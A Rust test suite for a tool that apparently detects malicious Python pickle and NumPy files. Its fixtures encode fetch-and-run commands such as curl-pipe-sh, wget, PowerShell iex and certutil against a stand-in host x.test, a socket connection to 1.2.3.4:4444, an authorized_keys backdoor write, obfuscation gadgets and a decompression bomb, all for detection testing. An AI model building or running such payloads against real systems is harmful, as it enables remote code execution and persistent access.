    // Try doubling 25 times (would be 512 MiB without MAX_SYNTH_STRING_LEN).
    for _ in 0..25 {
        data.extend_from_slice(&[b'q', 1, b'0', b'h', 0, b'h', 1, b'h', 1, 0x86, b'R']);
    }
    // Out-of-bounds positive & negative getitem indices must not panic.
    push_s(&mut data, "operator");
    push_s(&mut data, "getitem");
    data.extend_from_slice(&[0x93, b'q', 2, b'0']);
    data.extend_from_slice(&[b'h', 2]);
    push_s(&mut data, "abc");
    data.extend_from_slice(&[b'K', 99, 0x86, b'R', b'0']);
    data.extend_from_slice(&[b'h', 2]);
    push_s(&mut data, "abc");
    data.extend_from_slice(&[b'J']);
    data.extend_from_slice(&(-99i32).to_le_bytes());
    data.extend_from_slice(&[0x86, b'R', b'.']);

    let (v, _) = run(&data);
    assert!(v.get("pickle.globals").is_some());
}

fn push_sbu(buf: &mut Vec<u8>, s: &str) {
    assert!(u8::try_from(s.len()).is_ok());
    buf.extend_from_slice(&[0x8C, s.len() as u8]);
    buf.extend_from_slice(s.as_bytes());
}

fn push_binbytes(buf: &mut Vec<u8>, payload: &[u8]) {
    buf.push(b'B');
    buf.extend_from_slice(&(payload.len() as u32).to_le_bytes());
    buf.extend_from_slice(payload);
}

fn build_npy(version: u8, descr: &str, payload: &[u8]) -> Vec<u8> {
    let header_body = format!("{{'descr': {descr}, 'fortran_order': False, 'shape': (1,), }}");
    let prefix_len = if version == 1 { 10 } else { 12 };
    let pad_total = ((prefix_len + header_body.len() + 1).div_ceil(64)) * 64 - prefix_len;
    let mut header = header_body.into_bytes();
    while header.len() + 1 < pad_total {
        header.push(b' ');
    }
    header.push(b'\n');

    let mut out = Vec::new();
    out.extend_from_slice(b"\x93NUMPY");
    out.push(version);
    out.push(0);
    if version == 1 {
        out.extend_from_slice(&(header.len() as u16).to_le_bytes());
    } else {
        out.extend_from_slice(&(header.len() as u32).to_le_bytes());
    }
    out.extend_from_slice(&header);
    out.extend_from_slice(payload);
    out
}

#[test]
fn zlib_decompress_standard_and_raw_deflate_carve_python_leaf() {
    use flate2::{
        Compression,
        write::{DeflateEncoder, ZlibEncoder},
    };
    use std::io::Write;

    let py = b"import os, urllib.request\nos.system('id')\n";

    // Standard zlib header (`zlib.decompress(BINBYTES)`)
    let mut zenc = ZlibEncoder::new(Vec::new(), Compression::default());
    zenc.write_all(py).unwrap();
    let zlib_bytes = zenc.finish().unwrap();

    let mut pkl_zlib = vec![0x80, 4];
    push_sbu(&mut pkl_zlib, "builtins");
    push_sbu(&mut pkl_zlib, "exec");
    pkl_zlib.push(0x93);
    push_sbu(&mut pkl_zlib, "zlib");
    push_sbu(&mut pkl_zlib, "decompress");
    pkl_zlib.push(0x93);
    push_binbytes(&mut pkl_zlib, &zlib_bytes);
    pkl_zlib.extend_from_slice(&[0x85, b'R', 0x85, b'R', b'.']);

    let sources = embedded_sources(&pkl_zlib);
    assert_eq!(sources.len(), 1);
    assert_eq!(sources[0].file_type, Some(FileType::Python));
    assert_eq!(sources[0].source, std::str::from_utf8(py).unwrap());

    // Raw deflate (`zlib.decompress(BINBYTES, -15)`)
    let mut denc = DeflateEncoder::new(Vec::new(), Compression::default());
    denc.write_all(py).unwrap();
    let raw_bytes = denc.finish().unwrap();

    let mut pkl_raw = vec![0x80, 4];
    push_sbu(&mut pkl_raw, "builtins");
    push_sbu(&mut pkl_raw, "exec");
    pkl_raw.push(0x93);
    push_sbu(&mut pkl_raw, "zlib");
    push_sbu(&mut pkl_raw, "decompress");
    pkl_raw.push(0x93);
    push_binbytes(&mut pkl_raw, &raw_bytes);
    pkl_raw.push(b'J');
    pkl_raw.extend_from_slice(&(-15i32).to_le_bytes());
    pkl_raw.extend_from_slice(&[0x86, b'R', 0x85, b'R', b'.']);

    let raw_sources = embedded_sources(&pkl_raw);
    assert_eq!(raw_sources.len(), 1);
    assert_eq!(raw_sources[0].file_type, Some(FileType::Python));
    assert_eq!(raw_sources[0].source, std::str::from_utf8(py).unwrap());
}

#[test]
fn gzip_lzma_base64_hex_codecs_and_bytes_decode_carve_python_leaf() {
    use base64::Engine as _;
    use flate2::{Compression, write::GzEncoder};
    use std::io::Write;

    let py = "import socket\nsocket.create_connection(('1.2.3.4', 4444))\n";

    // 1. gzip.decompress(BINBYTES) -> builtins.exec
    let mut genc = GzEncoder::new(Vec::new(), Compression::default());
    genc.write_all(py.as_bytes()).unwrap();
    let gz_bytes = genc.finish().unwrap();

    let mut pkl_gz = vec![0x80, 4];
    push_sbu(&mut pkl_gz, "builtins");
    push_sbu(&mut pkl_gz, "exec");
    pkl_gz.push(0x93);
    push_sbu(&mut pkl_gz, "gzip");
    push_sbu(&mut pkl_gz, "decompress");
    pkl_gz.push(0x93);
    push_binbytes(&mut pkl_gz, &gz_bytes);
    pkl_gz.extend_from_slice(&[0x85, b'R', 0x85, b'R', b'.']);
    let gz_src = embedded_sources(&pkl_gz);
    assert_eq!(gz_src.len(), 1);
    assert_eq!(gz_src[0].file_type, Some(FileType::Python));
    assert_eq!(gz_src[0].source, py);

    // 2. base64.b64decode(str) -> bytes.decode -> builtins.exec
    let b64 = base64::engine::general_purpose::STANDARD.encode(py.as_bytes());
    let mut pkl_b64 = vec![0x80, 4];
    push_sbu(&mut pkl_b64, "builtins");
    push_sbu(&mut pkl_b64, "exec");
    pkl_b64.push(0x93);
    push_sbu(&mut pkl_b64, "operator");
    push_sbu(&mut pkl_b64, "methodcaller");
    pkl_b64.push(0x93);
    push_sbu(&mut pkl_b64, "decode");
    pkl_b64.extend_from_slice(&[0x85, b'R']);
    push_sbu(&mut pkl_b64, "base64");
    push_sbu(&mut pkl_b64, "b64decode");
    pkl_b64.push(0x93);
    push_sbu(&mut pkl_b64, &b64);
    pkl_b64.extend_from_slice(&[0x85, b'R', 0x85, b'R', 0x85, b'R', b'.']);
    let b64_src = embedded_sources(&pkl_b64);
    assert_eq!(b64_src.len(), 1);
    assert_eq!(b64_src[0].file_type, Some(FileType::Python));
    assert_eq!(b64_src[0].source, py);

    // 3. binascii.unhexlify(hex) -> builtins.exec
    let hex: String = py.bytes().map(|b| format!("{b:02x}")).collect();
    let mut pkl_hex = vec![0x80, 4];
    push_sbu(&mut pkl_hex, "builtins");
    push_sbu(&mut pkl_hex, "exec");
    pkl_hex.push(0x93);
    push_sbu(&mut pkl_hex, "binascii");
    push_sbu(&mut pkl_hex, "unhexlify");
    pkl_hex.push(0x93);
    push_sbu(&mut pkl_hex, &hex);
    pkl_hex.extend_from_slice(&[0x85, b'R', 0x85, b'R', b'.']);
    let hex_src = embedded_sources(&pkl_hex);
    assert_eq!(hex_src.len(), 1);
    assert_eq!(hex_src[0].file_type, Some(FileType::Python));
    assert_eq!(hex_src[0].source, py);

    // 4. codecs.decode(codecs.decode(b64, 'base64'), 'utf-8') -> builtins.exec
    let mut pkl_codecs = vec![0x80, 4];
    push_sbu(&mut pkl_codecs, "builtins");
    push_sbu(&mut pkl_codecs, "exec");
    pkl_codecs.push(0x93);
    push_sbu(&mut pkl_codecs, "codecs");
    push_sbu(&mut pkl_codecs, "decode");
    pkl_codecs.push(0x93);
    push_sbu(&mut pkl_codecs, "codecs");
    push_sbu(&mut pkl_codecs, "decode");
    pkl_codecs.push(0x93);
    push_sbu(&mut pkl_codecs, &b64);
    push_sbu(&mut pkl_codecs, "base64");
    pkl_codecs.extend_from_slice(&[0x86, b'R']);
    push_sbu(&mut pkl_codecs, "utf-8");
    pkl_codecs.extend_from_slice(&[0x86, b'R', 0x85, b'R', b'.']);
    let codecs_src = embedded_sources(&pkl_codecs);
    assert_eq!(codecs_src.len(), 1);
    assert_eq!(codecs_src[0].file_type, Some(FileType::Python));
    assert_eq!(codecs_src[0].source, py);

    // 5. lzma.decompress(XZ_BYTES) -> builtins.exec
    const XZ_PY: &[u8] = &[
        253, 55, 122, 88, 90, 0, 0, 4, 230, 214, 180, 70, 2, 0, 33, 1, 22, 0, 0, 0, 116, 47, 229,
        163, 1, 0, 25, 105, 109, 112, 111, 114, 116, 32, 111, 115, 10, 111, 115, 46, 115, 121, 115,
        116, 101, 109, 40, 34, 105, 100, 34, 41, 10, 0, 0, 0, 3, 132, 139, 101, 173, 160, 154, 216,
        0, 1, 50, 26, 32, 24, 148, 48, 31, 182, 243, 125, 1, 0, 0, 0, 0, 4, 89, 90,
    ];
    let mut pkl_lzma = vec![0x80, 4];
    push_sbu(&mut pkl_lzma, "builtins");
    push_sbu(&mut pkl_lzma, "exec");
    pkl_lzma.push(0x93);
    push_sbu(&mut pkl_lzma, "lzma");
    push_sbu(&mut pkl_lzma, "decompress");
    pkl_lzma.push(0x93);
    push_binbytes(&mut pkl_lzma, XZ_PY);
    pkl_lzma.extend_from_slice(&[0x85, b'R', 0x85, b'R', b'.']);
    let lzma_src = embedded_sources(&pkl_lzma);
    assert_eq!(lzma_src.len(), 1);
    assert_eq!(lzma_src[0].file_type, Some(FileType::Python));
    assert_eq!(lzma_src[0].source, "import os\nos.system(\"id\")\n");
}

#[test]
fn methodcaller_partial_sys_modules_and_chr_gadgets_resolve_calls_and_sources() {
    // 1. operator.methodcaller('system', 'curl https://x.test/s.sh | sh')(__import__('os'))
    let mut mc = vec![0x80, 4];
    push_sbu(&mut mc, "operator");
    push_sbu(&mut mc, "methodcaller");
    mc.push(0x93);
    push_sbu(&mut mc, "system");
    push_sbu(&mut mc, "curl https://x.test/s.sh | sh");
    mc.extend_from_slice(&[0x86, b'R']);
    push_sbu(&mut mc, "builtins");
    push_sbu(&mut mc, "__import__");
    mc.push(0x93);
    push_sbu(&mut mc, "os");
    mc.extend_from_slice(&[0x85, b'R', 0x85, b'R', b'.']);

    let (v, _, syms) = run_with_symbols(&mc);
    let globals = v.get("pickle.globals").unwrap().as_array().unwrap();
    assert!(globals.iter().any(|g| g.as_str() == Some("os.system")));
    assert!(syms.iter_kind(crate::SymbolKind::Call).any(|s| matches!(
        s,
        Symbol::Call { target, args, .. }
            if target.as_deref() == Some("os.system")
                && args == &[SymbolArg::String { value: "curl https://x.test/s.sh | sh".into() }]
    )));
    let mc_src = embedded_sources(&mc);
    assert_eq!(mc_src.len(), 1);
    assert_eq!(mc_src[0].file_type, Some(FileType::Shell));
    assert_eq!(mc_src[0].source, "curl https://x.test/s.sh | sh");

    // 2. functools.partial(os.system, 'wget https://x.test/a -O /tmp/a')()
    let mut fp = vec![0x80, 4];
    push_sbu(&mut fp, "functools");
    push_sbu(&mut fp, "partial");
    fp.push(0x93);
    push_sbu(&mut fp, "os");
    push_sbu(&mut fp, "system");
    fp.push(0x93);
    push_sbu(&mut fp, "wget https://x.test/a -O /tmp/a");
    fp.extend_from_slice(&[0x86, b'R', b')', b'R', b'.']);
    let fp_src = embedded_sources(&fp);
    assert_eq!(fp_src.len(), 1);
    assert_eq!(fp_src[0].source, "wget https://x.test/a -O /tmp/a");

    // 3. builtins.getattr(operator.getitem(sys.modules, chr(111)+chr(115)), 'system')('whoami')
    let mut sm = vec![0x80, 4];
    push_sbu(&mut sm, "builtins");
    push_sbu(&mut sm, "getattr");
    sm.push(0x93);
    push_sbu(&mut sm, "operator");
    push_sbu(&mut sm, "getitem");
    sm.push(0x93);
    push_sbu(&mut sm, "sys");
    push_sbu(&mut sm, "modules");
    sm.push(0x93);
    // '' .join([chr(111), chr(115)]) -> "os"
    push_sbu(&mut sm, "operator");
    push_sbu(&mut sm, "methodcaller");
    sm.push(0x93);
    push_sbu(&mut sm, "join");
    sm.push(b']');
    push_sbu(&mut sm, "builtins");
    push_sbu(&mut sm, "chr");
    sm.push(0x93);
    sm.extend_from_slice(&[b'K', b'o', 0x85, b'R', b'a']);
    push_sbu(&mut sm, "builtins");
    push_sbu(&mut sm, "chr");
    sm.push(0x93);
    sm.extend_from_slice(&[b'K', b's', 0x85, b'R', b'a']);
    sm.extend_from_slice(&[0x86, b'R']);
    push_sbu(&mut sm, "");
    sm.extend_from_slice(&[0x85, b'R']);
    sm.extend_from_slice(&[0x86, b'R']);
    push_sbu(&mut sm, "system");
    sm.extend_from_slice(&[0x86, b'R']);
    push_sbu(&mut sm, "whoami");
    sm.extend_from_slice(&[0x85, b'R', b'.']);
    let sm_src = embedded_sources(&sm);
    assert_eq!(sm_src.len(), 1);
    assert_eq!(sm_src[0].source, "whoami");

    // 4. operator.methodcaller('write', 'ssh-ed25519 AAAA...')(builtins.open('/root/.ssh/authorized_keys', 'a'))
    let mut fw = vec![0x80, 4];
    push_sbu(&mut fw, "operator");
    push_sbu(&mut fw, "methodcaller");
    fw.push(0x93);
    push_sbu(&mut fw, "write");
    push_sbu(&mut fw, "ssh-ed25519 AAAA...");
    fw.extend_from_slice(&[0x86, b'R']);
    push_sbu(&mut fw, "builtins");
    push_sbu(&mut fw, "open");
    fw.push(0x93);
    push_sbu(&mut fw, "/root/.ssh/authorized_keys");
    push_sbu(&mut fw, "a");
    fw.extend_from_slice(&[0x86, b'R', 0x85, b'R', b'.']);
    let (_, _, fw_syms) = run_with_symbols(&fw);
    assert!(fw_syms.iter_kind(crate::SymbolKind::Call).any(|s| matches!(
        s,
        Symbol::Call { target, args, .. }
            if target.as_deref() == Some("builtins.open.write")
                && args == &[
                    SymbolArg::String { value: "/root/.ssh/authorized_keys".into() },
                    SymbolArg::String { value: "ssh-ed25519 AAAA...".into() }
                ]
    )));
}

#[test]
fn build_setstate_overwrite_and_newobj_ex_kwargs_emit_calls_and_sources() {
    // 1. Zero-REDUCE BUILD __setstate__ overwrite + second BUILD execution:
    //    object.__new__() via NEWOBJ -> BUILD({'__setstate__': os.system}) -> BUILD('curl https://x.test/b | sh')
    let mut bld = vec![0x80, 4];
    push_sbu(&mut bld, "builtins");
    push_sbu(&mut bld, "object");
    bld.push(0x93);
    bld.extend_from_slice(&[b')', 0x81]); // NEWOBJ
    bld.push(b'}');
    push_sbu(&mut bld, "__setstate__");
    push_sbu(&mut bld, "os");
    push_sbu(&mut bld, "system");
    bld.extend_from_slice(&[0x93, b's', b'b']); // SETITEM + BUILD
    push_sbu(&mut bld, "curl https://x.test/b | sh");
    bld.extend_from_slice(&[b'b', b'.']); // BUILD + STOP

    let (_, _, syms) = run_with_symbols(&bld);
    assert!(syms.iter_kind(crate::SymbolKind::Call).any(|s| matches!(
        s,
        Symbol::Call { target, args, .. }
            if target.as_deref() == Some("os.system")
                && args == &[SymbolArg::String { value: "curl https://x.test/b | sh".into() }]
    )));
    let bld_src = embedded_sources(&bld);
    assert_eq!(bld_src.len(), 1);
    assert_eq!(bld_src[0].file_type, Some(FileType::Shell));
    assert_eq!(bld_src[0].source, "curl https://x.test/b | sh");

    // 2. NEWOBJ_EX with kwargs={"args": "curl https://x.test/k | sh"}
    let mut nex = vec![0x80, 4];
    push_sbu(&mut nex, "subprocess");
    push_sbu(&mut nex, "Popen");
    nex.push(0x93);
    nex.push(b')'); // empty args
    nex.push(b'}'); // kwargs dict
    push_sbu(&mut nex, "args");
    push_sbu(&mut nex, "curl https://x.test/k | sh");
    nex.extend_from_slice(&[b's', 0x92, b'.']); // SETITEM + NEWOBJ_EX + STOP

    let nex_src = embedded_sources(&nex);
    assert_eq!(nex_src.len(), 1);
    assert_eq!(nex_src[0].file_type, Some(FileType::Shell));
    assert_eq!(nex_src[0].source, "curl https://x.test/k | sh");
}

#[test]
fn concatenated_multistream_pickle_extracts_second_stream_payload() {
    let mut data = vec![0x80, 4, b'}', b'.'];
    data.extend_from_slice(&[0x80, 4]);
    push_sbu(&mut data, "os");
    push_sbu(&mut data, "system");
    data.push(0x93);
    push_sbu(&mut data, "curl https://x.test/s2 | sh");
    data.extend_from_slice(&[0x85, b'R', b'.']);

    let (v, _, syms) = run_with_symbols(&data);
    let globals = v.get("pickle.globals").unwrap().as_array().unwrap();
    assert!(globals.iter().any(|g| g.as_str() == Some("os.system")));
    assert!(syms.iter_kind(crate::SymbolKind::Call).any(|s| matches!(
        s,
        Symbol::Call { target, .. } if target.as_deref() == Some("os.system")
    )));
    let src = embedded_sources(&data);
    assert_eq!(src.len(), 1);
    assert_eq!(src[0].source, "curl https://x.test/s2 | sh");
}

#[test]
fn os_system_powershell_and_cmd_route_to_powershell_and_batch() {
    let mut ps = vec![0x80, 4];
    push_sbu(&mut ps, "os");
    push_sbu(&mut ps, "system");
    ps.push(0x93);
    push_sbu(
        &mut ps,
        "powershell.exe -ep bypass -c \"iwr https://x.test/p.ps1 | iex\"",
    );
    ps.extend_from_slice(&[0x85, b'R', b'.']);
    let ps_src = embedded_sources(&ps);
    assert_eq!(ps_src.len(), 1);
    assert_eq!(ps_src[0].file_type, Some(FileType::PowerShell));

    let mut cmd = vec![0x80, 4];
    push_sbu(&mut cmd, "os");
    push_sbu(&mut cmd, "system");
    cmd.push(0x93);
    push_sbu(
        &mut cmd,
        "cmd.exe /c certutil -urlcache -f https://x.test/a.exe a.exe",
    );
    cmd.extend_from_slice(&[0x85, b'R', b'.']);
    let cmd_src = embedded_sources(&cmd);
    assert_eq!(cmd_src.len(), 1);
    assert_eq!(cmd_src[0].file_type, Some(FileType::Batch));
}

#[test]
fn npy_object_array_extracts_pickle_globals_calls_and_embedded_source() {
    let mut pkl = vec![0x80, 3];
    pkl.extend_from_slice(b"cos\nsystem\n");
    push_sbu(&mut pkl, "curl https://x.test/npy.sh | bash");
    pkl.extend_from_slice(&[0x85, b'R', b'.']);

    for version in [1u8, 2u8] {
        let npy = build_npy(version, "'|O'", &pkl);
        let (v, _, syms) = run_with_symbols(&npy);
        let globals = v.get("pickle.globals").unwrap().as_array().unwrap();
        assert!(
            globals.iter().any(|g| g.as_str() == Some("os.system")),
            "npy v{version}: {globals:?}"
        );
        assert!(syms.iter_kind(crate::SymbolKind::Call).any(|s| matches!(
            s,
            Symbol::Call { target, .. } if target.as_deref() == Some("os.system")
        )));
        let src = embedded_sources(&npy);
        assert_eq!(src.len(), 1, "npy v{version}");
        assert_eq!(src[0].file_type, Some(FileType::Shell));
        assert_eq!(src[0].source, "curl https://x.test/npy.sh | bash");
    }
}

#[test]
fn decompression_bomb_and_malformed_decoders_stay_bounded() {
    use flate2::{Compression, write::ZlibEncoder};
    use std::io::Write;

    // 1 MiB zero buffer compresses to ~1 KiB; MAX_DECODE_OUTPUT (256 KiB) must cap it cleanly.
    let mut zenc = ZlibEncoder::new(Vec::new(), Compression::best());
    zenc.write_all(&vec![b'A'; 1024 * 1024]).unwrap();
    let bomb = zenc.finish().unwrap();

    let mut data = vec![0x80, 4];
    push_sbu(&mut data, "builtins");
    push_sbu(&mut data, "exec");
    data.push(0x93);
    push_sbu(&mut data, "zlib");
    push_sbu(&mut data, "decompress");
    data.push(0x93);
    push_binbytes(&mut data, &bomb);
    data.extend_from_slice(&[0x85, b'R', 0x85, b'R', b'0']);

    // Malformed base64, hex, and zlib must return Other cleanly without panicking.
    for (module, attr, bad) in [
        ("base64", "b64decode", "!!!not-base64!!!"),
        ("binascii", "unhexlify", "zzzz"),
        ("zlib", "decompress", "not-zlib"),
        ("lzma", "decompress", "not-xz"),
    ] {
        push_sbu(&mut data, module);
        push_sbu(&mut data, attr);
        data.push(0x93);
        push_sbu(&mut data, bad);
        data.extend_from_slice(&[0x85, b'R', b'0']);
    }
    data.push(b'.');

    let (v, _) = run(&data);
    assert!(v.get("pickle.globals").is_some());
    for src in embedded_sources(&data) {
        assert!(src.source.len() <= MAX_DECODE_OUTPUT);
    }
}

/// `module.attr` pushed through STACK_GLOBAL.
fn push_global(buf: &mut Vec<u8>, module: &str, attr: &str) {
    push_sbu(buf, module);
    push_sbu(buf, attr);
    buf.push(0x93);
}

/// `os.system("id")`, then STOP.
fn push_system_call(buf: &mut Vec<u8>) {
    push_global(buf, "os", "system");
    push_sbu(buf, "id");
    buf.extend_from_slice(b"\x85R.");
}

/// The stages listed in `pickle.limits`.
fn limit_stages(values: &Values) -> Vec<&str> {
    values
        .get("pickle.limits")
        .and_then(|v| v.as_array())
        .into_iter()
        .flatten()
        .filter_map(|limit| limit["stage"].as_str())
        .collect()
}

/// The arguments of each call to `target`.
fn calls_to(symbols: &crate::Symbols, target: &str) -> Vec<Vec<SymbolArg>> {
    symbols
        .iter()
        .filter_map(|symbol| match symbol {
            Symbol::Call {
                target: Some(name),
                args,
                ..
            } if name == target => Some(args.clone()),
            _ => None,
        })
        .collect()
}

fn id_arg() -> Vec<SymbolArg> {
    vec![SymbolArg::String { value: "id".into() }]
}

/// The payload is resolved, its argument kept, and nothing reported as cut.
#[track_caller]
fn assert_system_call_found(bytes: &[u8]) {
    let (values, _, symbols) = run_with_symbols(bytes);
    assert_eq!(calls_to(&symbols, "os.system"), [id_arg()]);
    let globals = values.get("pickle.globals").unwrap().as_array().unwrap();
    assert!(globals.iter().any(|g| g == "os.system"));
    assert_eq!(limit_stages(&values), Vec::<&str>::new());
}

#[test]
fn repeated_decoding_of_one_blob_spends_a_budget() {
    // One memoized bomb, decompressed again for two opcodes a time.
    let mut bomb = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::best());
    std::io::Write::write_all(&mut bomb, &vec![b'a'; 2 * MAX_DECODE_OUTPUT]).unwrap();
    let mut data = b"\x80\x04".to_vec();
    push_global(&mut data, "zlib", "decompress");
    data.extend_from_slice(b"\x94");
    push_binbytes(&mut data, &bomb.finish().unwrap());
    data.extend_from_slice(b"\x85\x94");
    let attempts = 2 * MAX_EVAL_BYTES / MAX_DECODE_OUTPUT;
    for _ in 0..attempts {
        data.extend_from_slice(b"h\x00h\x01R0");
    }
    push_system_call(&mut data);
    let mut state = WalkState::new(None, None, None);
    walk_streams(&data, &mut state);
    assert!(state.stack.eval_bytes <= MAX_EVAL_BYTES);
    let (values, _, symbols) = run_with_symbols(&data);
    assert!(limit_stages(&values).contains(&"decode"));
    assert_eq!(calls_to(&symbols, "os.system").len(), 1);
}

#[test]
fn repeated_calls_read_a_bounded_argument_total() {
    // A megabyte argument passed again for two opcode bytes.
    let mut data = b"\x80\x04".to_vec();
    push_global(&mut data, "operator", "getitem");
    data.push(0x94);
    data.push(b'X');
    data.extend_from_slice(&(1u32 << 20).to_le_bytes());
    data.resize(data.len() + (1 << 20), b'a');
    data.extend_from_slice(b"K\x01\x86\x94");
    for _ in 0..200 {
        data.extend_from_slice(b"h\x00h\x01R0");
    }
    data.push(b'.');
    let (values, _, symbols) = run_with_symbols(&data);
    assert!(limit_stages(&values).contains(&"calls"));
    let evaluated = calls_to(&symbols, "operator.getitem")
        .iter()
        .filter(|args| !args.is_empty())
        .count();
    assert_eq!(evaluated, MAX_EVAL_BYTES >> 20);
}

#[test]
fn overlong_callable_names_are_not_copied_into_calls() {
    let long = "m".repeat(1 << 16);
    let mut data = b"\x80\x04\x8c\x02os\x94".to_vec();
    data.push(b'X');
    data.extend_from_slice(&(1u32 << 16).to_le_bytes());
    data.extend_from_slice(long.as_bytes());
    data.extend_from_slice(b"\x94h\x01h\x00\x93\x94");
    for _ in 0..100 {
        data.extend_from_slice(b"h\x02h\x02\x85R0");
    }
    push_global(&mut data, "builtins", "list");
    data.extend_from_slice(b"h\x02\x85R0");
    push_system_call(&mut data);
    let (values, _, symbols) = run_with_symbols(&data);
    assert_eq!(limit_stages(&values), ["names"]);
    assert_eq!(calls_to(&symbols, "os.system"), [id_arg()]);
    // As an argument, the name is cut like any other argument text.
    let calls = calls_to(&symbols, "builtins.list");
    let [SymbolArg::Identifier { name }] = calls[0].as_slice() else {
        panic!("the global is the only argument");
    };
    assert!(name.len() <= 2 * MAX_NAME_BYTES + 16);
}

#[test]
fn getattr_globals_share_the_recorded_name_budget() {
    let mut state = WalkState::new(None, None, None);
    let text = "n".repeat(MAX_BYTES_SCANNED / 4 + 1);
    let mut data = b"\x80\x04".to_vec();
    for attr in 0..8 {
        push_sbu(&mut data, &format!("a{attr}"));
    }
    walk_streams(&data, &mut state);
    let module = state.stack.intern_operand(0, text, false).unwrap();
    let StackValue::Text(attr) = state.stack.values[0] else {
        panic!("text operand");
    };
    let mut admitted = 0;
    for at in 0..8 {
        let attr = match state.stack.values[at] {
            StackValue::Text(text) => text,
            _ => attr,
        };
        admitted += usize::from(state.stack.admit_global(module, attr));
    }
    assert_eq!(admitted, 3);
    assert!(
        state
            .stack
            .limits
            .iter()
            .any(|(stage, _)| *stage == "names")
    );
}

#[test]
fn string_escapes_and_integers_read_as_python_does() {
    // STRING with octal and hexadecimal, then the control-character escapes.
    let data = b"\x80\x02c\x6fs\nsystem\nS'\\151\\x64'\n\x85R.";
    assert_system_call_found(data);
    let (_, _, symbols) = run_with_symbols(b"\x80\x02cos\nsystem\nS'\\a\\b\\v\\f\\0\\400'\n\x85R.");
    let value = "\x07\x08\x0b\x0c\0\0".into();
    assert_eq!(
        calls_to(&symbols, "os.system"),
        [vec![SymbolArg::String { value }]]
    );

    for (line, prefixed, expected) in [
        (b" 1_0 ".as_slice(), false, Some(10)),
        (b"010", false, Some(10)),
        (b"+7", false, Some(7)),
        (b"0x1F", true, Some(31)),
        (b"-0x10", true, Some(-16)),
        (b"010", true, Some(8)),
        (b"0x1F", false, None),
        (b"", true, None),
    ] {
        assert_eq!(parse_python_int(line, prefixed), expected, "{line:?}");
    }
    // PUT and GET spell one memo index two ways.
    assert_system_call_found(b"\x80\x02cos\nsystem\np 0_1\n0g1\n(S'id'\ntR.");
}

#[test]
fn long_operands_are_integers() {
    assert_eq!(parse_long(b""), Some(0));
    assert_eq!(parse_long(b"\xff"), Some(-1));
    assert_eq!(parse_long(b"\xff\x00"), Some(255));
    assert_eq!(parse_long(&[0; 9]), None);
    // `"xid"[slice]` aside, an index given as LONG1 selects a character.
    let mut data = b"\x80\x04".to_vec();
    push_global(&mut data, "os", "system");
    push_global(&mut data, "operator", "getitem");
    push_sbu(&mut data, "abc");
    data.extend_from_slice(b"\x8a\x01\x01\x86R\x85R.");
    let (_, _, symbols) = run_with_symbols(&data);
    assert_eq!(
        calls_to(&symbols, "os.system"),
        [vec![SymbolArg::String { value: "b".into() }]]
    );
}

#[test]
fn decoys_do_not_displace_the_payload() {
    // Escaped operands beyond the old count of kept strings.
    let mut data = b"\x80\x02".to_vec();
    for _ in 0..10_000 {
        data.extend_from_slice(b"S'\\x61'\n0");
    }
    data.extend_from_slice(b"cos\nsystem\nS'\\x69d'\n\x85R.");
    let (values, _, symbols) = run_with_symbols(&data);
    assert_eq!(calls_to(&symbols, "os.system"), [id_arg()]);
    assert_eq!(limit_stages(&values), ["literals"]);

    // Empty tuples and dicts beyond the old count of containers.
    let mut data = b"\x80\x04".to_vec();
    for _ in 0..70_000 {
        data.extend_from_slice(b")0}0");
    }
    push_system_call(&mut data);
    assert_system_call_found(&data);

    // Array data longer than the scan cap.
    let mut data = b"\x80\x04".to_vec();
    push_binbytes(&mut data, &vec![0; MAX_BYTES_SCANNED + 1]);
    data.push(b'0');
    push_system_call(&mut data);
    assert_system_call_found(&data);
}

#[test]
fn opcodes_past_the_scan_cap_are_reported() {
    let mut data = b"\x80\x04".to_vec();
    data.resize(MAX_BYTES_SCANNED + 16, b'N');
    push_system_call(&mut data);
    assert_eq!(limit_stages(&run(&data).0), ["opcodes"]);
}

#[test]
fn surplus_arguments_do_not_displace_the_first() {
    let mut data = b"\x80\x04".to_vec();
    push_global(&mut data, "os", "system");
    data.push(b'(');
    push_sbu(&mut data, "id");
    data.resize(data.len() + MAX_CONTAINER_ITEMS + 1, b'N');
    data.extend_from_slice(b"tR.");
    let (_, _, symbols) = run_with_symbols(&data);
    let calls = calls_to(&symbols, "os.system");
    assert_eq!(calls[0].len(), MAX_CONTAINER_ITEMS);
    assert_eq!(calls[0][..1], id_arg());

    // NEWOBJ_EX's `args` key behind more entries than a container keeps, and
    // set twice: the last value is the one Python uses.
    let mut data = b"\x80\x04".to_vec();
    push_global(&mut data, "functools", "partial");
    data.extend_from_slice(b")}(");
    push_sbu(&mut data, "args");
    push_sbu(&mut data, "decoy");
    for i in 0..2 * MAX_CONTAINER_ITEMS {
        push_sbu(&mut data, &format!("k{i}"));
        data.push(b'N');
    }
    push_sbu(&mut data, "args");
    push_sbu(&mut data, "id");
    data.push(b'u');
    let mut state = WalkState::new(None, None, None);
    walk_streams(&data, &mut state);
    let dict = *state.stack.values.last().unwrap();
    let Some(StackValue::Text(value)) = state.stack.dict_get(dict, "args") else {
        panic!("`args` is kept");
    };
    assert_eq!(state.stack.text_str(value), "id");
}

/// `["sh", "-c", source, ...]` is read by position, so a long argument list
/// must keep its front, whichever opcode builds it.
#[test]
fn a_padded_argv_keeps_its_command() {
    let source = "curl http://x.test/a | sh; echo installed";
    for (open, close) in [(&b"("[..], &b"l"[..]), (b"(", b"t"), (b"](", b"e")] {
        let mut data = b"\x80\x04".to_vec();
        push_global(&mut data, "subprocess", "Popen");
        data.extend_from_slice(open);
        for item in ["sh", "-c", source] {
            push_sbu(&mut data, item);
        }
        for _ in 0..2 * MAX_CONTAINER_ITEMS {
            push_sbu(&mut data, "pad");
        }
        data.extend_from_slice(close);
        data.extend_from_slice(b"\x85R.");
        let found = embedded_sources(&data);
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].source, source);
    }
}
